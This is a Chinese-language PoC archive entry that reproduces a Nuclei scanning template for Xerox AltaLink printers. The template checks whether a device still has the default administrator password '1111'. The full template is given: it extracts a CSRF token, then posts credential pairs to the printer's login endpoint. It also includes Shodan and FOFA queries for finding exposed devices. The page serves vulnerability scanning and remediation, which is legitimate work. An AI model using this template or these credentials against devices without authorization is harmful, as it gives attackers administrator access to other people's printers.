---
title: 'xerox-altalink-default-login: Xerox AltaLink Printer - Default Login'
cve: ''
severity: 中危
type: ''
vendor: xerox
product: altalink
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox-altalink-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fWWoCTrG3QkRqt9bY_St5CcU-7LGBvJ_0PY89F7vbKGs7RM4CzdrmGBS34ncP2yYw3h1whkuMJBUYJjNluvNYpgGg04AgLs8EFJChxFByukg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox-altalink-default-login.yaml
---

# xerox-altalink-default-login: Xerox AltaLink Printer - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fWWoCTrG3QkRqt9bY_St5CcU-7LGBvJ_0PY89F7vbKGs7RM4CzdrmGBS34ncP2yYw3h1whkuMJBUYJjNluvNYpgGg04AgLs8EFJChxFByukg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：altalink
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Xerox AltaLink C8030, C8050, and C8055 printers may retain the default administrator password 1111.This template checks that shared default password; devices using a serial-number-based password are outside its credential set.

## PoC

```yaml
id: xerox-altalink-default-login

info:
  name: Xerox AltaLink Printer - Default Login
  author: mr-pmillz
  severity: medium
  description: |
    Xerox AltaLink C8030, C8050, and C8055 printers may retain the default administrator password 1111.
    This template checks that shared default password; devices using a serial-number-based password are outside its credential set.
  impact: |
    An attacker can access the Embedded Web Server with administrator privileges and modify printer settings.
  remediation: |
    Change the administrator password to a unique value and restrict access to the Embedded Web Server to trusted hosts.
  reference:
    - https://download.support.xerox.com/pub/docs/ALB80XX/userdocs/any-os/en_GB/XeroxAltaLinkSeries_sag_en-us.pdf
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 3
    shodan-query: 'http.html:"AltaLink"'
    fofa-query: 'body="AltaLink"'
    vendor: xerox
    product: altalink
  tags: default-login,xerox,altalink,printer

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /properties/authentication/login.php?tab=stat&redir=%2Fstat%2Fwelcome.php%3Ftab%3Dstatus HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: csrf_token
        group: 1
        part: body
        internal: true
        regex:
          - '<input\stype="hidden"\sname="CSRFToken"\svalue="([[:alnum:]]{128})">'

  - raw:
      - |
        POST /userpost/xerox.set HTTP/1.1
        Host: {{Hostname}}
        Cookie: statusSelected=n1; statusNumNodes=8;
        Content-Type: application/x-www-form-urlencoded

        _fun_function=HTTP_Authenticate_fn&NextPage=%2Fproperties%2Fauthentication%2FluidLogin.php%3Ftype%3D%26authStatus%3D&frmwebUsername={{username}}&frmwebPassword={{password}}&frmaltDomain=default&CSRFToken={{csrf_token}}

    payloads:
      username:
        - admin
        - Admin
      password:
        - "1111"
    attack: clusterbomb

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "document.location = '/stat/welcome.php';"
          - "document.location = '/stat/welcome.php?tab=status';"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201515bf3af78dbc48a7da5d88e2b4d045bcd9b56c7643b1db19fd4ee552eee5f0022100816d0431d7bf1fd59ff15adbf58f34a3dc352a0194f352baa41ed1c44306be02:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_xerox-altalink-default-login-xerox-altalink-printer-default-login.yaml`](../../pocs/2026/2026_xerox-altalink-default-login-xerox-altalink-printer-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox-altalink-default-login.yaml
